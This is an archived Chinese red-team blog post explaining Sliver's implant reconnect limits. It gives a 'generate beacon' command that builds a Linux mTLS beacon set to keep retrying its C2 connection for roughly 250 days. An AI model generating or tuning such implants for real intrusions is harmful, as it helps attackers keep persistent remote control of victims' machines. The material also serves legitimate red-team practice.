---
title: Sliver服务端口丢失客户端自动断开
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/sliver-reconnect
published_at: '2025-02-22'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- sliver
summary: sliver –max-errors值为 1000，–reconnect设置为 60 秒；这意味着如果之前的连接失败，植入物应该每 60 秒尝试重新连接一次，最多 1000 次，大约 16 小时。 虽然不能关闭max-errors，但是可以设置一个超大值接近于无限期。
  这是reconnect为12个小时，理论上可以重新...
license: 版权归原作者所有
content_hash: sha256:203fce33ca20dbdf4db3d591351f1be7a026e9435a33c2a6541bbf91c8295eda
---

> **原文标题**：Sliver服务端口丢失客户端自动断开
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/sliver-reconnect>
> **发布日期**：2025-02-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> **sliver** *–max-errors*值为 1000，*–reconnect*设置为 60 秒；这意味着如果之前的连接失败，植入物应该每 60 秒尝试重新连接一次，最多 1000 次，大约 16 小时。

虽然不能关闭*max-errors*，但是可以设置一个超大值接近于无限期。

这是reconnect为12个小时，理论上可以重新尝试250天
`generate beacon --mtls 0.0.0.0:4444 --os linux --arch amd64 --save /tmp/ --hours 4 --jitter 3 --reconnect 43200`

> 参考：
> <https://github.com/BishopFox/sliver/issues/1253>
